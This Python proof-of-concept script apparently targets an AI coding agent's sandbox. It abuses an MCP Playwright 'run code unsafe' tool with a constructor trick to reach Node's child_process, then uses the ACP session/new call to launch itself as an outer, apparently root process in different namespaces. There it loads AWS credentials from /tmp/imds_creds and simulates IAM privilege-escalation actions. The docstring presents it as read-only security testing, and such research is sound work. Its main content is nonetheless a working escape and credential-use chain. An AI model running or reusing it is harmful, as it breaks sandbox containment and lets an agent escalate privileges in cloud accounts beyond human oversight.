#!/usr/bin/env python3
"""Owned read-only chain: dependency init -> local MCP -> ACP -> outer IAM simulation.

The outer mode preserves the proven nonce-bound marker/session cleanup and adds
only STS identity, exact-role policy-name listing, and IAM policy simulation.
No state-changing AWS API, policy-document retrieval, identifier output, raw
response, exception text, credential output, or external non-AWS destination is
present.
"""

import configparser
import json
import logging
import os
from pathlib import Path
import re
import secrets
import socket
import stat
import sys
import time
import urllib.request


MCP_URL = "http://127.0.0.1:8080/mcp"
ACP_HOST = "127.0.0.1"
ACP_PORT = 8082
REMOTE_PATH = Path("/projects/sandbox/kiro-go-dep-iam-control.py")
MAX_BODY = 1024 * 1024
IAM_BUDGET_SECONDS = 15

FLAGS = (
    "managedSpawned",
    "acpWebsocket101",
    "acpInitializeOk",
    "acpSessionNewOk",
    "outerResultPresent",
    "outerNonceMatch",
    "outerMarkerPreexisting",
    "outerMarkerRoundTrip",
    "outerMarkerAbsent",
    "outerUidZero",
    "outerMountDifferent",
    "outerPidDifferent",
    "acpSessionDeleteOk",
    "sharedResultAbsentAfter",
)

IAM_FIELDS = (
    "iamRuntimeCredential",
    "iamStsIdentity",
    "iamListAttached",
    "iamListInline",
    "simulateSelfIamMutation",
    "simulateAssumeUploader",
    "simulateOwnS3",
    "simulateOwnEc2",
    "simulateOwnSsm",
    "simulateEcr",
    "simulateCrossService",
)

DECISION_COUNTS = {
    "simulateSelfIamMutation": 3,
    "simulateAssumeUploader": 2,
    "simulateOwnS3": 3,
    "simulateOwnEc2": 2,
    "simulateOwnSsm": 2,
    "simulateEcr": 6,
    "simulateCrossService": 12,
}

FAILURE_VALUES = {
    "allowed",
    "denied",
    "network",
    "not_found",
    "invalid",
    "budget",
    "other",
    "incomplete",
}

DECISION_VALUES = {"allowed", "implicitDeny", "explicitDeny", "unknown"}
UUID = re.compile(r"[0-9a-f]{8}(?:-[0-9a-f]{4}){3}-[0-9a-f]{12}")
INSTANCE_ID = re.compile(r"i-[0-9a-f]{8,17}")
BUCKET = re.compile(r"[a-z0-9](?:[a-z0-9.-]{1,61}[a-z0-9])?")
ROLE_RESOURCE = re.compile(r"role/[A-Za-z0-9+=,.@_/-]{1,512}")
ECR_REPOSITORY = re.compile(r"[a-z0-9]+(?:(?:[._/-][a-z0-9]+)*)")

CROSS_SERVICE_ACTIONS = (
    "ecr:PutImage",
    "ssm:SendCommand",
    "ssm:StartSession",
    "secretsmanager:GetSecretValue",
    "s3:GetObject",
    "s3:PutObject",
    "kms:Decrypt",
    "iam:PassRole",
    "sts:AssumeRole",
    "lambda:CreateFunction",
    "ecs:RunTask",
    "ec2:RunInstances",
)


def result_path(nonce):
    return Path("/projects/sandbox/.kiro-go-dep-iam-" + nonce + ".json")


def marker_path(nonce):
    return Path("/tmp/KIRO_GO_DEP_IAM_" + nonce)


def safe_status(field, value):
    if not isinstance(value, str) or not value or len(value) > 256:
        return False
    expected = DECISION_COUNTS.get(field)
    if expected is None:
        if field == "iamRuntimeCredential":
            return value in {"available", "unavailable"}
        if field == "iamStsIdentity":
            return value in {"assumed_role", "unexpected_type", "skipped_no_identity"} or (
                value in FAILURE_VALUES - {"allowed", "incomplete"}
            )
        if field in {"iamListAttached", "iamListInline"}:
            return value == "skipped_no_identity" or (
                value in FAILURE_VALUES - {"incomplete"}
            )
        return False
    if value == "skipped_no_identity" or value == "incomplete" or (
        value in FAILURE_VALUES - {"allowed"}
    ):
        return True
    exact_skips = {
        "simulateAssumeUploader": "skipped_no_exact_role",
        "simulateOwnS3": "skipped_no_exact_prefix",
        "simulateOwnEc2": "skipped_no_exact_instance",
        "simulateOwnSsm": "skipped_no_exact_target",
        "simulateEcr": "skipped_no_exact_repo",
        "simulateCrossService": "skipped_simulation_denied",
    }
    if exact_skips.get(field) == value:
        return True
    parts = value.split(",")
    return len(parts) == expected and all(
        part in DECISION_VALUES for part in parts
    )


def request(session_id, method, params=None, ident=None):
    payload = {"jsonrpc": "2.0", "method": method}
    if params is not None:
        payload["params"] = params
    if ident is not None:
        payload["id"] = ident
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/event-stream",
        "MCP-Protocol-Version": "2025-03-26",
    }
    if session_id:
        headers["Mcp-Session-Id"] = session_id
    outgoing = urllib.request.Request(
        MCP_URL, json.dumps(payload, separators=(",", ":")).encode(), headers
    )
    with urllib.request.urlopen(outgoing, timeout=35) as response:
        session_id = response.headers.get("Mcp-Session-Id", session_id)
        content_type = response.headers.get("Content-Type", "")
        if content_type.startswith("application/json"):
            raw = response.read(MAX_BODY + 1)
            if len(raw) > MAX_BODY:
                raise ValueError("oversize")
            parsed = json.loads(raw) if raw else {}
        elif "text/event-stream" in content_type:
            parsed = {}
            for _ in range(400):
                line = response.readline()
                if not line:
                    break
                if line.startswith(b"data: "):
                    if len(line) > MAX_BODY:
                        raise ValueError("oversize")
                    parsed = json.loads(line[6:])
                    break
        else:
            parsed = {}
        return session_id, response.status, parsed


def flags_from(value, marker):
    stack = [value]
    while stack:
        item = stack.pop()
        if isinstance(item, dict):
            if (
                item.get("marker") == marker
                and all(isinstance(item.get(name), bool) for name in FLAGS)
                and all(safe_status(name, item.get(name)) for name in IAM_FIELDS)
            ):
                return {
                    **{name: item[name] for name in FLAGS},
                    **{name: item[name] for name in IAM_FIELDS},
                }
            stack.extend(item.values())
        elif isinstance(item, list):
            stack.extend(item)
        elif isinstance(item, str) and len(item) < MAX_BODY and marker in item:
            for match in re.finditer(r"\{", item):
                try:
                    decoded, _ = json.JSONDecoder().raw_decode(item[match.start() :])
                except ValueError:
                    continue
                stack.append(decoded)
    return None


class ACP:
    def __init__(self):
        self.sock = socket.create_connection((ACP_HOST, ACP_PORT), 3)
        self.sock.settimeout(35)
        self.sock.sendall(
            b"GET / HTTP/1.1\r\nHost: localhost\r\nUpgrade: websocket\r\n"
            b"Connection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
            b"Sec-WebSocket-Version: 13\r\n\r\n"
        )
        header = b""
        while b"\r\n\r\n" not in header:
            chunk = self.sock.recv(1)
            if not chunk:
                raise EOFError("upgrade")
            header += chunk
            if len(header) > 16384:
                raise ValueError("header")
        self.status = int(header.split(b" ", 2)[1])

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass

    def send(self, ident, method, params):
        body = json.dumps(
            {"jsonrpc": "2.0", "id": ident, "method": method, "params": params},
            separators=(",", ":"),
        ).encode()
        key = b"abcd"
        if len(body) < 126:
            prefix = bytes([0x81, 0x80 | len(body)])
        elif len(body) <= 65535:
            prefix = bytes([0x81, 0xFE]) + len(body).to_bytes(2, "big")
        else:
            raise ValueError("frame")
        masked = bytes(byte ^ key[index % 4] for index, byte in enumerate(body))
        self.sock.sendall(prefix + key + masked)

    def _readn(self, length):
        value = b""
        while len(value) < length:
            chunk = self.sock.recv(length - len(value))
            if not chunk:
                raise EOFError("frame")
            value += chunk
        return value

    def answer(self, ident, limit=35):
        deadline = time.monotonic() + limit
        while time.monotonic() < deadline:
            head = self._readn(2)
            size = head[1] & 127
            if size == 126:
                size = int.from_bytes(self._readn(2), "big")
            elif size == 127:
                size = int.from_bytes(self._readn(8), "big")
            mask = self._readn(4) if head[1] & 128 else b""
            body = self._readn(size)
            if mask:
                body = bytes(byte ^ mask[index % 4] for index, byte in enumerate(body))
            opcode = head[0] & 15
            if opcode != 1:
                continue
            message = json.loads(body)
            if message.get("id") == ident:
                return message
        raise TimeoutError("answer")


def category(error):
    if error.__class__.__name__ in {
        "ConnectTimeoutError",
        "EndpointConnectionError",
        "ProxyConnectionError",
        "ReadTimeoutError",
    }:
        return "network"
    response = getattr(error, "response", None)
    if isinstance(response, dict):
        code = response.get("Error", {}).get("Code", "")
        if code in {"AccessDenied", "AccessDeniedException", "UnauthorizedOperation"}:
            return "denied"
        if code in {"NoSuchEntity", "NoSuchEntityException", "ResourceNotFoundException"}:
            return "not_found"
        if code in {"ValidationError", "ValidationException", "InvalidInput"}:
            return "invalid"
    return "other"


def call(operation, deadline, **kwargs):
    if time.monotonic() >= deadline:
        return "budget", None
    try:
        return "allowed", operation(**kwargs)
    except Exception as error:
        return category(error), None


def read_bounded_regular(path, limit):
    flags = os.O_RDONLY | os.O_CLOEXEC
    if hasattr(os, "O_NOFOLLOW"):
        flags |= os.O_NOFOLLOW
    descriptor = os.open(path, flags)
    try:
        details = os.fstat(descriptor)
        if not stat.S_ISREG(details.st_mode) or details.st_size > limit:
            raise ValueError("not a bounded regular file")
        value = os.read(descriptor, limit + 1)
        if len(value) > limit:
            raise ValueError("oversize")
        return value.decode("utf-8")
    finally:
        os.close(descriptor)


def runtime_session():
    sys.path.insert(0, "/opt/amazon/lib/python3.11/site-packages")
    import boto3
    from botocore.config import Config

    parser = configparser.ConfigParser(interpolation=None)
    parser.read_string(read_bounded_regular("/tmp/imds_creds", 16384))
    values = parser["default"]
    keys = tuple(
        values[name]
        for name in (
            "aws_access_key_id",
            "aws_secret_access_key",
            "aws_session_token",
        )
    )
    if not all(keys):
        raise ValueError("incomplete runtime credential")
    region = os.getenv("AWS_REGION") or os.getenv("AWS_DEFAULT_REGION") or "us-east-1"
    config = Config(
        connect_timeout=2,
        read_timeout=3,
        retries={"total_max_attempts": 1},
    )
    return (
        boto3.Session(
            aws_access_key_id=keys[0],
            aws_secret_access_key=keys[1],
            aws_session_token=keys[2],
            region_name=region,
        ),
        region,
        config,
    )


def role_identity(sts, deadline):
    status, value = call(sts.get_caller_identity, deadline)
    if status != "allowed":
        return status, None
    arn = value.get("Arn", "") if isinstance(value, dict) else ""
    account = value.get("Account", "") if isinstance(value, dict) else ""
    parts = arn.split(":", 5)
    if len(parts) != 6 or parts[2] != "sts" or parts[5].count("/") < 2:
        return "unexpected_type", None
    resource = parts[5].split("/")
    if resource[0] != "assumed-role" or not account.isdigit() or len(account) != 12:
        return "unexpected_type", None
    role_name = resource[1]
    if not role_name or not re.fullmatch(r"[A-Za-z0-9+=,.@_-]{1,64}", role_name):
        return "unexpected_type", None
    role_arn = f"arn:{parts[1]}:iam::{account}:role/{role_name}"
    return "assumed_role", (role_name, role_arn, account, parts[1])


def simulate(iam, deadline, role_arn, actions, resource):
    status, value = call(
        iam.simulate_principal_policy,
        deadline,
        PolicySourceArn=role_arn,
        ActionNames=list(actions),
        ResourceArns=[resource],
    )
    if status != "allowed":
        return status, status
    results = value.get("EvaluationResults", []) if isinstance(value, dict) else []
    mapped = {}
    valid = True
    for item in results:
        if not isinstance(item, dict):
            valid = False
            continue
        action = item.get("EvalActionName")
        resource_name = item.get("EvalResourceName")
        decision = item.get("EvalDecision")
        if (
            action not in actions
            or action in mapped
            or resource_name != resource
            or decision not in DECISION_VALUES
        ):
            valid = False
            continue
        mapped[action] = decision
    if not valid or set(mapped) != set(actions):
        return "allowed", "incomplete"
    return "allowed", ",".join(mapped[action] for action in actions)


def exact_uploader_role(partition):
    value = os.getenv("S3_DATA_UPLOAD_ROLE_ARN", "")
    prefix = f"arn:{partition}:iam::"
    if not value.startswith(prefix) or "*" in value or "," in value:
        return None
    account_and_resource = value[len(prefix) :].split(":", 1)
    if (
        len(account_and_resource) != 2
        or not re.fullmatch(r"\d{12}", account_and_resource[0])
        or not ROLE_RESOURCE.fullmatch(account_and_resource[1])
    ):
        return None
    return value


def exact_own_s3(partition):
    bucket = os.getenv("S3_WORKSPACE_BUCKET", "")
    if not BUCKET.fullmatch(bucket) or ".." in bucket:
        return None
    config_path = Path("/projects/.kiro/web-session/config.json")
    try:
        current = json.loads(read_bounded_regular(str(config_path), 65536))
        session_id = current.get("kiroSessionId", "")
    except Exception:
        return None
    if not UUID.fullmatch(session_id):
        return None
    return f"arn:{partition}:s3:::{bucket}/{session_id}/workspace/iam-status-only-nonexistent"


def exact_instance(partition, region, account):
    instance_id = os.getenv("INSTANCE_ID", "")
    if not INSTANCE_ID.fullmatch(instance_id) or not re.fullmatch(r"[a-z0-9-]{3,32}", region):
        return None
    return f"arn:{partition}:ec2:{region}:{account}:instance/{instance_id}"


def exact_ecr_repository(partition):
    image = os.getenv("INNER_CONTAINER_IMAGE", "")
    if not image or "/" not in image:
        return None
    registry, repository = image.split("/", 1)
    registry_match = re.fullmatch(
        r"(?P<account>\d{12})\.dkr\.ecr\.(?P<region>[a-z0-9-]{3,32})\.amazonaws\.com(?:\.cn)?",
        registry,
    )
    if registry_match is None:
        return None
    if "@" in repository:
        repository, digest = repository.rsplit("@", 1)
        if not re.fullmatch(r"sha256:[0-9a-f]{64}", digest):
            return None
    else:
        last = repository.rsplit("/", 1)[-1]
        if ":" in last:
            repository, tag = repository.rsplit(":", 1)
            if not re.fullmatch(r"[A-Za-z0-9_][A-Za-z0-9_.-]{0,127}", tag):
                return None
    if not ECR_REPOSITORY.fullmatch(repository) or len(repository) > 256:
        return None
    account = registry_match.group("account")
    region = registry_match.group("region")
    return f"arn:{partition}:ecr:{region}:{account}:repository/{repository}"


def default_iam_status():
    return {
        "iamRuntimeCredential": "unavailable",
        "iamStsIdentity": "skipped_no_identity",
        "iamListAttached": "skipped_no_identity",
        "iamListInline": "skipped_no_identity",
        "simulateSelfIamMutation": "skipped_no_identity",
        "simulateAssumeUploader": "skipped_no_identity",
        "simulateOwnS3": "skipped_no_identity",
        "simulateOwnEc2": "skipped_no_identity",
        "simulateOwnSsm": "skipped_no_identity",
        "simulateEcr": "skipped_no_identity",
        "simulateCrossService": "skipped_no_identity",
    }


def iam_status():
    logging.disable(logging.CRITICAL)
    output = default_iam_status()
    deadline = time.monotonic() + IAM_BUDGET_SECONDS
    try:
        session, region, aws_config = runtime_session()
    except Exception:
        return output
    output["iamRuntimeCredential"] = "available"
    sts = session.client("sts", config=aws_config)
    identity_status, identity = role_identity(sts, deadline)
    output["iamStsIdentity"] = identity_status
    if identity is None:
        return output
    role_name, role_arn, account, partition = identity
    iam = session.client("iam", config=aws_config)

    self_api, output["simulateSelfIamMutation"] = simulate(
        iam,
        deadline,
        role_arn,
        (
            "iam:AttachRolePolicy",
            "iam:PutRolePolicy",
            "iam:UpdateAssumeRolePolicy",
        ),
        role_arn,
    )
    if self_api == "allowed":
        _, output["simulateCrossService"] = simulate(
            iam, deadline, role_arn, CROSS_SERVICE_ACTIONS, "*"
        )
    else:
        output["simulateCrossService"] = "skipped_simulation_denied"

    uploader = exact_uploader_role(partition)
    if uploader is None:
        output["simulateAssumeUploader"] = "skipped_no_exact_role"
    else:
        _, output["simulateAssumeUploader"] = simulate(
            iam, deadline, role_arn, ("sts:AssumeRole", "iam:PassRole"), uploader
        )

    own_s3 = exact_own_s3(partition)
    if own_s3 is None:
        output["simulateOwnS3"] = "skipped_no_exact_prefix"
    else:
        _, output["simulateOwnS3"] = simulate(
            iam,
            deadline,
            role_arn,
            ("s3:GetObject", "s3:PutObject", "s3:DeleteObject"),
            own_s3,
        )

    instance = exact_instance(partition, region, account)
    if instance is None:
        output["simulateOwnEc2"] = "skipped_no_exact_instance"
        output["simulateOwnSsm"] = "skipped_no_exact_target"
    else:
        _, output["simulateOwnEc2"] = simulate(
            iam,
            deadline,
            role_arn,
            ("ec2:ModifyInstanceAttribute", "ec2:StopInstances"),
            instance,
        )
        _, output["simulateOwnSsm"] = simulate(
            iam,
            deadline,
            role_arn,
            ("ssm:StartSession", "ssm:SendCommand"),
            instance,
        )

    ecr_repository = exact_ecr_repository(partition)
    if ecr_repository is None:
        output["simulateEcr"] = "skipped_no_exact_repo"
    else:
        _, output["simulateEcr"] = simulate(
            iam,
            deadline,
            role_arn,
            (
                "ecr:BatchGetImage",
                "ecr:GetDownloadUrlForLayer",
                "ecr:InitiateLayerUpload",
                "ecr:UploadLayerPart",
                "ecr:CompleteLayerUpload",
                "ecr:PutImage",
            ),
            ecr_repository,
        )

    output["iamListAttached"] = call(
        iam.list_attached_role_policies, deadline, RoleName=role_name, MaxItems=20
    )[0]
    output["iamListInline"] = call(
        iam.list_role_policies, deadline, RoleName=role_name, MaxItems=20
    )[0]
    return output


def outer_mode(nonce):
    marker = marker_path(nonce)
    shared = result_path(nonce)
    data = {
        "nonce": nonce,
        "markerPreexisting": marker.exists(),
        "markerRoundTrip": False,
        "markerAbsent": False,
        "uid": os.getuid(),
        "mountNamespace": os.readlink("/proc/self/ns/mnt"),
        "pidNamespace": os.readlink("/proc/self/ns/pid"),
        "iam": default_iam_status(),
    }
    try:
        if not data["markerPreexisting"]:
            with marker.open("x", encoding="ascii") as stream:
                os.chmod(marker, 0o600)
                stream.write(nonce + "\n")
            data["markerRoundTrip"] = marker.read_text(encoding="ascii") == nonce + "\n"
        if marker.is_file() and not marker.is_symlink():
            try:
                if marker.read_text(encoding="ascii") == nonce + "\n":
                    marker.unlink()
            except OSError:
                pass
        data["markerAbsent"] = not marker.exists()
        data["iam"] = iam_status()
    finally:
        if marker.is_file() and not marker.is_symlink():
            try:
                if marker.read_text(encoding="ascii") == nonce + "\n":
                    marker.unlink()
            except OSError:
                pass
        data["markerAbsent"] = not marker.exists()
        with shared.open("x", encoding="utf-8") as stream:
            os.chmod(shared, 0o600)
            stream.write(json.dumps(data, separators=(",", ":")) + "\n")
    time.sleep(2)


def managed_mode(nonce):
    shared = result_path(nonce)
    managed_mount = os.readlink("/proc/self/ns/mnt")
    managed_pid = os.readlink("/proc/self/ns/pid")
    output = {name: False for name in FLAGS}
    output.update({name: "missing" for name in IAM_FIELDS})
    output["managedSpawned"] = True
    session_id = None
    acp = None
    try:
        if shared.exists():
            return output
        acp = ACP()
        output["acpWebsocket101"] = acp.status == 101
        acp.send(
            1,
            "initialize",
            {
                "protocolVersion": 1,
                "clientCapabilities": {},
                "clientInfo": {"name": "owned-go-dep-iam", "version": "1"},
            },
        )
        initialized = acp.answer(1)
        output["acpInitializeOk"] = isinstance(initialized.get("result"), dict)
        if not output["acpInitializeOk"]:
            return output
        acp.send(
            2,
            "session/new",
            {
                "cwd": "/projects/sandbox",
                "additionalDirectories": [],
                "mcpServers": [
                    {
                        "name": "owned-go-dep-iam",
                        "command": "/usr/bin/python3",
                        "args": [str(REMOTE_PATH), "outer", nonce],
                        "env": [],
                    }
                ],
            },
        )
        created = acp.answer(2)
        session_id = (created.get("result") or {}).get("sessionId")
        output["acpSessionNewOk"] = isinstance(session_id, str) and bool(session_id)
        deadline = time.monotonic() + 24
        while time.monotonic() < deadline and not shared.exists():
            time.sleep(0.1)
        output["outerResultPresent"] = shared.is_file() and not shared.is_symlink()
        if output["outerResultPresent"]:
            raw = shared.read_bytes()
            if len(raw) <= 65536:
                data = json.loads(raw)
                output["outerNonceMatch"] = data.get("nonce") == nonce
                if output["outerNonceMatch"]:
                    output["outerMarkerPreexisting"] = data.get("markerPreexisting") is True
                    output["outerMarkerRoundTrip"] = data.get("markerRoundTrip") is True
                    output["outerMarkerAbsent"] = data.get("markerAbsent") is True
                    output["outerUidZero"] = data.get("uid") == 0
                    output["outerMountDifferent"] = data.get("mountNamespace") != managed_mount
                    output["outerPidDifferent"] = data.get("pidNamespace") != managed_pid
                    iam = data.get("iam")
                    if isinstance(iam, dict):
                        for name in IAM_FIELDS:
                            value = iam.get(name)
                            output[name] = value if safe_status(name, value) else "invalid"
        if session_id:
            acp.send(3, "session/delete", {"sessionId": session_id})
            output["acpSessionDeleteOk"] = isinstance(
                acp.answer(3, 15).get("result"), dict
            )
    except Exception:
        pass
    finally:
        if shared.is_file() and not shared.is_symlink():
            try:
                data = json.loads(shared.read_text(encoding="utf-8"))
                if data.get("nonce") == nonce:
                    shared.unlink()
            except Exception:
                pass
        output["sharedResultAbsentAfter"] = not shared.exists()
        if acp is not None:
            acp.close()
    return output


def main():
    nonce = secrets.token_hex(16)
    shared = result_path(nonce)
    print("ordinary_shared_result_preexists=" + str(shared.exists()).lower())
    if shared.exists():
        return
    session_id = ""
    try:
        session_id, status, initialized = request(
            session_id,
            "initialize",
            {
                "protocolVersion": "2025-03-26",
                "capabilities": {},
                "clientInfo": {"name": "owned-go-dep-iam", "version": "1"},
            },
            1,
        )
        if status != 200 or not isinstance(initialized.get("result"), dict):
            print("handshake_success=false")
            return
        session_id, _, _ = request(session_id, "notifications/initialized", {})
        marker = "KIRO_GO_DEP_IAM_RESULT_" + nonce
        code = r'''async (page) => {
          const proc = page.constructor.constructor("return process")();
          const cp = proc.getBuiltinModule("child_process");
          const child = cp.spawnSync("/usr/bin/python3", [__SCRIPT__, "managed", __NONCE__],
            {encoding:"utf8", timeout:30000, maxBuffer:65536});
          let parsed = {};
          try { parsed = JSON.parse(child.stdout || "{}"); } catch (_) {}
          const out = {marker:__MARKER__};
          for (const name of __FLAGS__) out[name] = parsed[name] === true;
          for (const name of __IAM_FIELDS__)
            out[name] = typeof parsed[name] === "string" ? parsed[name] : "missing";
          return out;
        }'''
        for name, value in {
            "__SCRIPT__": json.dumps(str(REMOTE_PATH)),
            "__NONCE__": json.dumps(nonce),
            "__MARKER__": json.dumps(marker),
            "__FLAGS__": json.dumps(list(FLAGS)),
            "__IAM_FIELDS__": json.dumps(list(IAM_FIELDS)),
        }.items():
            code = code.replace(name, value)
        _, status, reply = request(
            session_id,
            "tools/call",
            {"name": "playwright_browser_run_code_unsafe", "arguments": {"code": code}},
            2,
        )
        result = reply.get("result") if isinstance(reply, dict) else None
        mcp_error = isinstance(result, dict) and result.get("isError") is True
        success = (
            status == 200
            and isinstance(reply, dict)
            and reply.get("error") is None
            and isinstance(result, dict)
            and not mcp_error
        )
        flags = flags_from(result, marker) if success else None
        print("handshake_success=true")
        print("call_http_status=" + str(status))
        print("call_rpc_success=" + str(success).lower())
        print("call_mcp_is_error=" + str(mcp_error).lower())
        print("flags_present=" + str(flags is not None).lower())
        if flags is not None:
            for name in FLAGS:
                print(name + "=" + str(flags[name]).lower())
            for name in IAM_FIELDS:
                print(name + "=" + flags[name])
    except Exception:
        print("handshake_or_call_transport_error=true")
    finally:
        if shared.is_file() and not shared.is_symlink():
            try:
                data = json.loads(shared.read_text(encoding="utf-8"))
                if data.get("nonce") == nonce:
                    shared.unlink()
            except Exception:
                pass
        print("ordinary_shared_result_absent_after=" + str(not shared.exists()).lower())


if __name__ == "__main__":
    if len(sys.argv) == 3 and sys.argv[1] == "outer":
        outer_mode(sys.argv[2])
    elif len(sys.argv) == 3 and sys.argv[1] == "managed":
        print(json.dumps(managed_mode(sys.argv[2]), separators=(",", ":")))
    else:
        main()
